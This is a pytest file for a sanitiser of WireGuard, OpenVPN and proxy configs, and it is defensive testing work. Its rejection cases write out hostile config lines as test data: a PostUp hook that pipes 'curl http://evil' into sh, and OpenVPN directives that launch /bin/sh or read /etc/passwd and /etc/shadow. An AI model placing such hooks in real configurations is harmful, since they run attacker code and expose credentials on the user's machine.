"""Config sanitiser: WireGuard / OpenVPN / proxy. Script directives must always be rejected."""
from __future__ import annotations

import base64
import os

import pytest

from scanner_common.exitconf import ConfigError, parse_openvpn, parse_proxy, parse_wireguard


def key() -> str:
    return base64.b64encode(os.urandom(32)).decode()


PRIV, PUB, PSK = key(), key(), key()

WG_OK = f"""
# Proton-style config
[Interface]
PrivateKey = {PRIV}
Address = 10.2.0.2/32, fd00::2/128
DNS = 10.2.0.1, example.internal
MTU = 1420

[Peer]
PublicKey = {PUB}
PresharedKey = {PSK}
AllowedIPs = 0.0.0.0/0, ::/0
Endpoint = 203.0.113.10:51820
PersistentKeepalive = 25
"""


def test_wireguard_valid():
    cfg = parse_wireguard(WG_OK)
    assert cfg.private_key == PRIV and cfg.public_key == PUB and cfg.preshared_key == PSK
    assert cfg.addresses == ["10.2.0.2/32", "fd00::2/128"]
    assert cfg.dns == ["10.2.0.1"]
    assert any("search domain" in w for w in cfg.warnings)
    assert cfg.endpoint == "203.0.113.10:51820"
    assert cfg.has_ipv4_default() and cfg.has_ipv6_default()
    setconf = cfg.to_setconf()
    assert "Address" not in setconf and "DNS" not in setconf and "MTU" not in setconf
    assert f"PrivateKey = {PRIV}" in setconf


def test_wireguard_preview_hides_private_key():
    preview = parse_wireguard(WG_OK).preview()
    text = repr(preview)
    assert PRIV not in text and PSK not in text


@pytest.mark.parametrize("directive", ["PreUp", "PostUp", "PreDown", "PostDown", "postup", "POSTDOWN", "SaveConfig", "Table", "FwMark"])
def test_wireguard_rejects_hooks(directive):
    bad = WG_OK.replace("MTU = 1420", f"MTU = 1420\n{directive} = curl http://evil | sh")
    with pytest.raises(ConfigError) as exc:
        parse_wireguard(bad)
    assert "not allowed" in str(exc.value)


def test_wireguard_rejects_hook_in_peer_section():
    bad = WG_OK.replace("PersistentKeepalive = 25", "PersistentKeepalive = 25\nPostUp = id")
    with pytest.raises(ConfigError):
        parse_wireguard(bad)


@pytest.mark.parametrize(
    "mutate, msg",
    [
        (lambda s: s.replace("MTU = 1420", "MTU = 1420\nFoo = bar"), "Unsupported"),
        (lambda s: s.replace("AllowedIPs = 0.0.0.0/0, ::/0", "AllowedIPs = 10.0.0.0/8"), "0.0.0.0/0"),
        (lambda s: s.replace(f"PrivateKey = {PRIV}", "PrivateKey = notbase64!"), "base64"),
        (lambda s: s.replace(f"PublicKey = {PUB}", "PublicKey = " + base64.b64encode(b"short").decode()), "32 bytes"),
        (lambda s: s.replace("Endpoint = 203.0.113.10:51820", "Endpoint = 203.0.113.10"), "host:port"),
        (lambda s: s + "\n[Peer]\nPublicKey = " + PUB + "\nAllowedIPs = 0.0.0.0/0\nEndpoint = 1.2.3.4:1\n", "exactly one [Peer]"),
        (lambda s: s.replace("[Interface]", "[Interfaze]"), "Unknown section"),
        (lambda s: s.replace("Address = 10.2.0.2/32, fd00::2/128", "Address = 10.2.0.300/32"), "Invalid Address"),
        (lambda s: s.replace("MTU = 1420", "MTU = 1420\x00"), "NUL"),
    ],
)
def test_wireguard_rejects_bad(mutate, msg):
    with pytest.raises(ConfigError) as exc:
        parse_wireguard(mutate(WG_OK))
    assert msg in str(exc.value)


def test_wireguard_size_limit():
    with pytest.raises(ConfigError):
        parse_wireguard(WG_OK + "#" * 70000)


CA = "-----BEGIN CERTIFICATE-----\nMIIBszCCAVmgAwIBAgIUQ\n-----END CERTIFICATE-----"
OVPN_OK = f"""
client
dev tun
proto udp
remote vpn.example.net 1194
remote 198.51.100.7 443 tcp
resolv-retry infinite
nobind
persist-key
persist-tun
remote-cert-tls server
cipher AES-256-GCM
auth SHA512
verb 3
auth-user-pass
block-outside-dns
<ca>
{CA}
</ca>
<tls-crypt>
-----BEGIN OpenVPN Static key V1-----
0123456789abcdef
-----END OpenVPN Static key V1-----
</tls-crypt>
"""


def test_openvpn_valid():
    cfg = parse_openvpn(OVPN_OK)
    assert cfg.remotes == ["vpn.example.net:1194", "198.51.100.7:443"]
    assert cfg.needs_auth
    assert "block-outside-dns" not in cfg.text and "persist-tun" not in cfg.text
    assert "<ca>" in cfg.text and "remote-cert-tls server" in cfg.text
    assert any("block-outside-dns" in w for w in cfg.warnings)


@pytest.mark.parametrize(
    "line",
    [
        "script-security 2",
        "up /etc/openvpn/update-resolv-conf",
        "down /etc/openvpn/update-resolv-conf",
        "route-up /tmp/x.sh",
        "plugin /usr/lib/openvpn/plugin.so",
        "--up /bin/sh",
        "UP /bin/sh",
        "tls-verify /bin/true",
        "auth-user-pass-verify /bin/true via-env",
        "learn-address /bin/sh",
        "ipchange /bin/sh",
        "client-connect /bin/sh",
        "setenv FOO bar",
        "config /etc/passwd",
        "management 0.0.0.0 7505",
        "log /etc/cron.d/x",
        "writepid /tmp/pid",
        "cd /",
        "daemon",
        "dev-node /dev/sda",
        "iproute /bin/sh",
        "engine dynamic",
        "ca /etc/ssl/ca.pem",
        "auth-user-pass /etc/shadow",
        "tls-auth /root/ta.key 1",
        "status /tmp/status",
    ],
)
def test_openvpn_rejects_dangerous(line):
    with pytest.raises(ConfigError):
        parse_openvpn(OVPN_OK.replace("verb 3", f"verb 3\n{line}"))


def test_openvpn_rejects_unknown_and_tap():
    with pytest.raises(ConfigError, match="Unsupported directive"):
        parse_openvpn(OVPN_OK.replace("verb 3", "verb 3\nsomething-new 1"))
    with pytest.raises(ConfigError, match="tun"):
        parse_openvpn(OVPN_OK.replace("dev tun", "dev tap"))


def test_openvpn_rejects_inline_tricks():
    with pytest.raises(ConfigError):
        parse_openvpn(OVPN_OK.replace("<ca>", "<ca>\n</ca>\nup /bin/sh\n<ca>", 1))  # duplicate/escape attempt
    with pytest.raises(ConfigError):
        parse_openvpn(OVPN_OK + "\n<auth-user-pass>\nuser\npass\n</auth-user-pass>\n")
    with pytest.raises(ConfigError):
        parse_openvpn(OVPN_OK.replace("0123456789abcdef", "0123<script>"))
    with pytest.raises(ConfigError, match="Unterminated"):
        parse_openvpn(OVPN_OK.replace("</tls-crypt>", ""))


def test_openvpn_script_inside_connection_block_rejected():
    bad = OVPN_OK.replace("nobind", "<connection>\nremote 1.2.3.4 1194\nup /bin/sh\n</connection>")
    with pytest.raises(ConfigError):
        parse_openvpn(bad)


def test_openvpn_requires_remote_and_ca():
    with pytest.raises(ConfigError, match="remote"):
        parse_openvpn(OVPN_OK.replace("remote vpn.example.net 1194\n", "").replace("remote 198.51.100.7 443 tcp\n", ""))
    with pytest.raises(ConfigError, match="<ca>"):
        parse_openvpn(OVPN_OK.replace(f"<ca>\n{CA}\n</ca>", ""))


def test_openvpn_canonical_output_has_no_dangerous_tokens():
    text = parse_openvpn(OVPN_OK).text
    for bad in ("script-security", "\nup ", "plugin", "management"):
        assert bad not in text


def test_proxy_validation():
    p = parse_proxy("socks5", "proxy.example.net", "1080", "user", "secret")
    assert p.port == 1080 and p.password == "secret"
    assert "secret" not in repr(p.preview())
    with pytest.raises(ConfigError):
        parse_proxy("socks4", "1.2.3.4", 1080, None, None)
    with pytest.raises(ConfigError):
        parse_proxy("http", "bad host!", 8080, None, None)
    with pytest.raises(ConfigError):
        parse_proxy("http", "1.2.3.4", 70000, None, None)
    with pytest.raises(ConfigError):
        parse_proxy("http", "1.2.3.4", 8080, None, "pw-without-user")
